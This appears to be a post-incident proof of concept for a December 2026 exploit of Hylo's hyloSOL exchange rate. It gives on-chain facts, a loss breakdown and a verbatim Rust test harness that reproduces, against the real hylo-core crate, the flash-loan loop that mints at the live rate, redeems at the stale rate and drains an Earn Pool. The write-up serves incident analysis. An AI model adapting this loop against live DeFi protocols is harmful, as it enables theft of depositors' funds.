Hylo — proof of concept

The exploit was reproduced against Hylo's own published crate. `hylo-core` 2.7.7 is on crates.io, so a
third-party harness (`BhariGowda/fully-reproduced-executable-exploits-poCs`, folder
`solana/hylo-hylosol-rate`, published 2026-12-12) drives the real `LstExchangeContext`, `TotalSolCache`,
`SplStakePool`, `Conversion` and Earn Pool helpers rather than re-implementing protocol math. It is quoted
verbatim below. The harness is scenario-scaled; the shape and the sign of every result match the incident.

On-chain facts it models

  attack window       2026-12-11 22:16:29 - 22:16:41 UTC, 11 flash-loan transactions in 12 seconds
  borrowed            322,000 SOL (~$18M) from Kamino and Solend inside the same transactions
  donated             25,000 SOL pushed straight into the hyloSOL stake pool, no tokens minted for it
  live rate           1.0895 -> 1.2309 SOL per hyloSOL, about +13%, inside one block
  stored rate         unchanged, ~1.0895, until the next epoch boundary (epochs are ~2 days)
  loop                sell hyloSOL to Hylo at the live rate, get it back through xSOL at the stored rate
  loss                9,863,670 hyUSD burned out of the Earn Pool (78% of the pool)
  split (Hylo's own)  $5.19M attacker net · $2.68M protocol fees on the attack trades · $1.61M to hyloSOL
                      holders · $0.38M execution costs and price impact
  exit                36 Solana -> Ethereum bridge transfers, all to one address; one address later swapped
                      1,428 ETH for ~2.08M USDS and deposited into Sky's sUSDS
  containment         22:29 UTC emergency pause, 13 minutes after the first transaction; still paused
  audit history       Accretion's July 2026 audit raised exactly this (finding ACC-I1, "Same-Epoch Stale LST
                      Prices Can Misprice LST Swaps and Leak Vault Value"); Hylo acknowledged it without a fix,
                      citing "low intra-epoch value differentials", and the finding was downgraded to
                      Informational

The harness, verbatim (module docs, parameters, and the full reuse of the real crate)

//! Hylo hyloSOL stored-vs-live exchange-rate exploit (2026-12-11), reconstructed
//! by driving the REAL `hylo-core` 2.7.7 crate. No protocol math is reimplemented
//! here: every valuation, fee, conversion and projection call below is a public
//! function of hylo-core, pulled from crates.io.
//!
//! Root cause (hylo-core 2.7.7):
//!   * `exchange_context/lst.rs:102` `LstExchangeContext::load` reads the protocol's
//!     total collateral from `total_sol_cache.get_validated(clock.epoch())`
//!     (`lst/total_sol_cache.rs:85`). That cache is only refreshed at epoch start
//!     via `set` (`lst/total_sol_cache.rs:74`); intra-epoch it is just incremented
//!     and decremented by raw flow. `get_validated` checks only that the epoch
//!     matches, never that the cached rate still matches the live stake pool.
//!   * Every mint/redeem valuation (`projected_mint_state` lst.rs:160,
//!     `projected_redeem_state` lst.rs:256, `token_conversion` lst.rs:377) takes an
//!     independent `&LstSolPrice`, which production derives live from
//!     `SplStakePool::true_price()` (`lst/stake_pool.rs:63`) ->
//!     `LstSolPrice::convert_lst_to_sol` (`lst/sol_price.rs:87`).
//!   * Nothing in hylo-core reconciles the cached total against the live stake-pool
//!     rate. On 2026-12-11 the two diverged ~13%. Two operations in the same epoch
//!     window, one valuing hyloSOL at the live rate and one at the epoch-stale
//!     cached rate, let a flash-loan-funded mint/redeem round-trip extract the gap.
//!
//! What this harness proves, against the real code:
//!   A mint leg driven with the live rate and a redeem leg driven with the stale
//!   rate net ~ (rate gap - real fee schedule) in LST per round-trip, while the
//!   same round-trip driven with a single consistent rate nets <= 0 (the crate's
//!   own floor-favours-protocol invariant). Looping drains an Earn Pool of hyUSD.
//!

// Exploit-day scenario parameters (scaled; proportions match the real incident)
// ---------------------------------------------------------------------------

const EPOCH: u64 = 650;
const SLOT: u64 = 300_000;
const NOW: i64 = 1_000_000;

/// SOL/USD at $171.03, N9 bits, zero confidence spread so the mechanism is read
/// without the (protocol-favourable) bid/ask margin a real Pyth conf would add.
const SOL_USD_BITS: u64 = 171_030_000_000;
const SOL_USD_CONF: u64 = 0;

/// hyUSD virtual supply (N6). Chosen so the live-rate surface sits in the mint
/// fee curve domain [1.50, 1.70] and the stale-rate surface sits in the redeem
/// fee curve domain [1.30, 1.50].
const STABLECOIN_SUPPLY_BITS: u64 = 11_700_000_000_000; // 11.7M hyUSD

/// Live stake pool: 113,000 SOL backing 100,000 hyloSOL -> true price 1.13.
const LIVE_LAMPORTS_BITS: u64 = 113_000_000_000_000;
const LIVE_SUPPLY_BITS: u64 = 100_000_000_000_000;
/// Epoch-stale stake pool the cache was last set from: 1.00.
const STALE_LAMPORTS_BITS: u64 = 100_000_000_000_000;
const STALE_SUPPLY_BITS: u64 = 100_000_000_000_000;

/// Cached total SOL on each valuation surface (N9). Live = 113,000, stale = 100,000.
const LIVE_CACHE_SOL_BITS: u64 = 113_000_000_000_000;
const STALE_CACHE_SOL_BITS: u64 = 100_000_000_000_000;

/// Flash-loaned hyloSOL per round-trip (N9): 1,000 hyloSOL.
const LOAN_LST_BITS: u64 = 1_000_000_000_000;

/// 11 flash loans in 12 seconds (real incident).
const LOOPS: u64 = 11;

/// ~13% divergence between live and stale hyloSOL/SOL rate.
const GAP: f64 = 0.13;

fn clock() -> Clock {
    Clock {
        slot: SLOT,
        epoch_start_timestamp: NOW - 100,
        epoch: EPOCH,
        leader_schedule_epoch: EPOCH + 1,
        unix_timestamp: NOW,
    }
}


fn build_context(cache_sol_bits: u64) -> Result<LstExchangeContext<Clock>, Box<dyn Error>> {
    let mut cache = TotalSolCache::new(EPOCH);
    cache.set(UFix64::<N9>::new(cache_sol_bits), EPOCH)?;

    let vstable = VirtualStablecoin {
        supply: UFix64::<N6>::new(STABLECOIN_SUPPLY_BITS).into(),
    };

    let oracle_config = OracleConfig::new(60, UFix64::<N9>::new(10_000_000));
    let feed = sol_usd_feed();
    let (sell, buy) = curve_configs();

    let ctx = LstExchangeContext::load(
        clock(),
        &cache,
        UFix64::<N9>::new(1_500_000_000), // stablecoin mint threshold 1.50
        oracle_config,
        levercoin_fees(),
        &feed,
        vstable,
        None, // no levercoin mint account needed for stablecoin legs
        sell,
        buy,
    )?;
    Ok(ctx)
}

/// Live hyloSOL/SOL price (1.13) from a real `SplStakePool::true_price()`.
fn live_price() -> Result<LstSolPrice, Box<dyn Error>> {
    let pool = SplStakePool {
        total_lamports: UFix64::<N9>::new(LIVE_LAMPORTS_BITS),
        pool_token_supply: UFix64::<N9>::new(LIVE_SUPPLY_BITS),
        last_update_epoch: EPOCH,
    };
    Ok(pool.true_price()?)
}

/// Epoch-stale hyloSOL/SOL price (1.00) the cache was last set from.
fn stale_price() -> Result<LstSolPrice, Box<dyn Error>> {
    let pool = SplStakePool {
        total_lamports: UFix64::<N9>::new(STALE_LAMPORTS_BITS),
        pool_token_supply: UFix64::<N9>::new(STALE_SUPPLY_BITS),
        last_update_epoch: EPOCH,
    };
    Ok(pool.true_price()?)
}

/// Reads an `LstSolPrice` (stored as a raw `UFixValue64`) as f64.
fn price_f64(p: &LstSolPrice) -> f64 {
    let v: UFix64<N9> = p.price.try_into().expect("lst price exp");
    v.to_f64()
}

/// One mint->redeem round-trip. `mint_ctx`/`mint_price` is the surface the hyUSD
/// is minted on; `redeem_ctx`/`redeem_price` is the surface it is redeemed on.
/// Returns (lst_out, hyusd_routed, mint_fee_rate, redeem_fee_rate).
fn round_trip(
    mint_ctx: &LstExchangeContext<Clock>,
    mint_price: &LstSolPrice,
    redeem_ctx: &LstExchangeContext<Clock>,
    redeem_price: &LstSolPrice,
    loan: UFix64<N9>,
) -> Result<(UFix64<N9>, UFix64<N6>, f64, f64), Box<dyn Error>> {
    // MINT leg: real stablecoin mint fee (interpolated curve at projected CR) then
    // real LST->hyUSD conversion, all on the mint surface / mint rate.
    let mint_fee = mint_ctx.stablecoin_mint_fee(mint_price, loan)?;
    let lst_after_fee = mint_fee.amount_remaining;
    let hyusd_minted = mint_ctx
        .token_conversion(mint_price)?
        .lst_to_token(lst_after_fee, mint_ctx.stablecoin_nav()?)?;

    // REDEEM leg: real hyUSD->LST conversion then real stablecoin redeem fee, on
    // the redeem surface / redeem rate. No reconciliation against the mint rate.
    let lst_gross = redeem_ctx
        .token_conversion(redeem_price)?
        .token_to_lst(hyusd_minted, redeem_ctx.stablecoin_nav()?)?;
    let redeem_fee = redeem_ctx.stablecoin_redeem_fee(redeem_price, lst_gross)?;
    let lst_out = redeem_fee.amount_remaining;

    let mint_fee_rate = mint_fee.fees_extracted.to_f64() / loan.to_f64();
    let redeem_fee_rate = if lst_gross.to_f64() > 0.0 {
        redeem_fee.fees_extracted.to_f64() / lst_gross.to_f64()
    } else {
        0.0
    };
    Ok((lst_out, hyusd_minted, mint_fee_rate, redeem_fee_rate))
}

#[test]
fn hylosol_rate_divergence_drains_earn_pool() -> Result<(), Box<dyn Error>> {
    let loan = UFix64::<N9>::new(LOAN_LST_BITS);

    // Two valuation surfaces present in the same epoch window with no reconciliation.
    let live_ctx = build_context(LIVE_CACHE_SOL_BITS)?; // hyloSOL at live 1.13
    let stale_ctx = build_context(STALE_CACHE_SOL_BITS)?; // hyloSOL at stale 1.00
    let live = live_price()?;
    let stale = stale_price()?;

    println!("hylo-core 2.7.7 | hyloSOL stored-vs-live rate divergence");
    println!(
        "  live  CR {:?}  mode {}",
        live_ctx.collateral_ratio(),
        live_ctx.rebalance_mode()
    );
    println!(
        "  stale CR {:?}  mode {}",
        stale_ctx.collateral_ratio(),
        stale_ctx.rebalance_mode()
    );
    println!(
        "  live rate {:.6}  stale rate {:.6}  gap {:.2}%",
        price_f64(&live),
        price_f64(&stale),
        (price_f64(&live) / price_f64(&stale) - 1.0) * 100.0
    );

    // -------------------------------------------------------------------
    // Control, at the real Conversion layer where the extraction arithmetic
    // actually lives (the fee curves above are deliberately split by CR
    // domain: mint needs CR >= 1.50, redeem needs CR <= 1.50, so a single
    // fee-gated round-trip is only valid at exactly 1.50; the mechanism is
    // isolated here instead).
    //
    //   (a) SAME rate in and out: hylo-core's `Conversion` floors toward the
    //       protocol, so a round-trip never returns more than it took.
    //   (b) DIVERGENT rate (live mint, stale redeem): out ~ in * live/stale,
    //       i.e. the full ~13% gap, before any fees. This is the bug.
    // -------------------------------------------------------------------
    let nav = live_ctx.stablecoin_nav()?;

    let same_hyusd = live_ctx.token_conversion(&live)?.lst_to_token(loan, nav)?;
    let same_out = live_ctx.token_conversion(&live)?.token_to_lst(same_hyusd, nav)?;
    println!(
        "\ncontrol (a) single rate : in {:.6} -> out {:.6} hyloSOL",
        loan.to_f64(),
        same_out.to_f64()
    );
    if same_out.to_f64() > loan.to_f64() {
        return Err(format!("single-rate round-trip profited: {same_out:?}").into());
    }

    let div_hyusd = live_ctx.token_conversion(&live)?.lst_to_token(loan, nav)?;
    let div_out = stale_ctx.token_conversion(&stale)?.token_to_lst(div_hyusd, nav)?;
    let div_frac = div_out.to_f64() / loan.to_f64() - 1.0;
    println!(
        "control (b) live->stale : in {:.6} -> out {:.6} hyloSOL  (+{:.2}%)",
        loan.to_f64(),
        div_out.to_f64(),
        div_frac * 100.0
    );
    if (div_frac - GAP).abs() > 0.001 {
        return Err(format!("divergent conversion gap {div_frac:.4} not ~= {GAP}").into());
    }

    // -------------------------------------------------------------------
    // Exploit: mint on the live-rate surface, redeem on the stale-rate
    // surface. Loop like the 11 flash loans, draining an Earn Pool of hyUSD.
    // -------------------------------------------------------------------
    let (first_out, hyusd_per_loop, _, _) =
        round_trip(&live_ctx, &live, &stale_ctx, &stale, loan)?;

    // Earn Pool seeded so 11 loops fully drain it (real: 9.8637M hyUSD burned).
    let pool_start_bits = hyusd_per_loop.bits.saturating_mul(LOOPS);
    let mut pool = UFix64::<N6>::new(pool_start_bits);
    let lp_supply = UFix64::<N6>::new(pool_start_bits);
    // Real Earn Pool LP accounting, driven once to show the helper in the loop.
    let lp_nav = earn_pool_math::lp_token_nav(pool, lp_supply)?;
    println!(
        "\nEarn Pool seeded {:.2} hyUSD, LP nav {:.6}",
        pool.to_f64(),
        lp_nav.to_f64()
    );

    // 0.10% pool withdrawal fee (N4) routed to hyloSOL holders.
    let pool_withdrawal_fee = UFix64::<N4>::new(10);

    let mut total_profit_lst = 0.0f64;
    let mut total_burned_hyusd = 0.0f64;
    let mut prev_pool = pool.to_f64() + 1.0;

    println!("\nloop |   hyUSD routed | hyloSOL out |  net hyloSOL |  net % | pool left");
    for i in 1..=LOOPS {
        let (lst_out, hyusd_routed, mint_rate, redeem_rate) =
            round_trip(&live_ctx, &live, &stale_ctx, &stale, loan)?;

        let net_lst = lst_out.to_f64() - loan.to_f64();
        let net_frac = net_lst / loan.to_f64();

        // Each round-trip must profit, by ~ (gap - real fee schedule).
        if net_lst <= 0.0 {
            return Err(format!("loop {i} did not profit: out {lst_out:?}").into());
        }
        if !(0.10..0.13).contains(&net_frac) {
            return Err(format!("loop {i} net fraction {net_frac:.4} outside expected band").into());
        }
        let expected = GAP - mint_rate - redeem_rate;
        if (net_frac - expected).abs() > 0.01 {
            return Err(format!(
                "loop {i}: net {net_frac:.4} far from gap-minus-fees {expected:.4}"
            ).into());
        }

        // Drain the Earn Pool by the routed hyUSD; real withdrawal-fee split.
        let holder_fee =
            earn_pool_math::stablecoin_withdrawal_fee(hyusd_routed, pool_withdrawal_fee)?;
        let burned = holder_fee.amount_remaining;
        pool = pool.checked_sub(&burned).unwrap_or(UFix64::zero());

        if pool.to_f64() >= prev_pool {
            return Err(format!("loop {i}: pool did not decrease").into());
        }
        prev_pool = pool.to_f64();

        total_profit_lst += net_lst;
        total_burned_hyusd += burned.to_f64();

        println!(
            " {:>3} | {:>14.2} | {:>11.6} | {:>12.6} | {:>5.2}% | {:>9.2}",
            i,
            hyusd_routed.to_f64(),
            lst_out.to_f64(),
            net_lst,
            net_frac * 100.0,
            pool.to_f64()
        );
    }

    let _ = first_out;
    let profit_usd = total_profit_lst * price_f64(&live) * (SOL_USD_BITS as f64 / 1e9);

    println!("\nextracted over {LOOPS} loops:");
    println!("  attacker net : {total_profit_lst:.4} hyloSOL (~${profit_usd:.0} scenario-scaled)");
    println!("  Earn Pool hyUSD burned: {total_burned_hyusd:.2}");
    println!("  Earn Pool remaining   : {:.2}", pool.to_f64());

    // Pool is drained to within one loop's throughput.
    if pool.to_f64() > hyusd_per_loop.to_f64() {
        return Err(format!("Earn Pool not drained: {} left", pool.to_f64()).into());
    }
    if total_profit_lst <= 0.0 {
        return Err(format!("no value extracted").into());
    }

    Ok(())
}


What the harness asserts, and why it is the whole bug

  - control (a): mint and redeem with the SAME rate never returns more than it took — hylo-core floors toward
    the protocol, so the arithmetic is not broken.
  - control (b): mint valued live, redeem valued stale, returns exactly the live/stale gap (~13%) before fees.
  - the loop: each of 11 rounds nets between 10% and 13%, matching gap-minus-fees, and each round burns hyUSD
    out of the Earn Pool until it is drained to within one round's throughput.

  That is the incident in miniature: the protocol is internally consistent at any single rate and arbitrageable
  across two. The 25,000 SOL donation is only the lever that moves the live rate; the loss is the gap between
  the two rates multiplied by the size the flash loan can push through the loop.
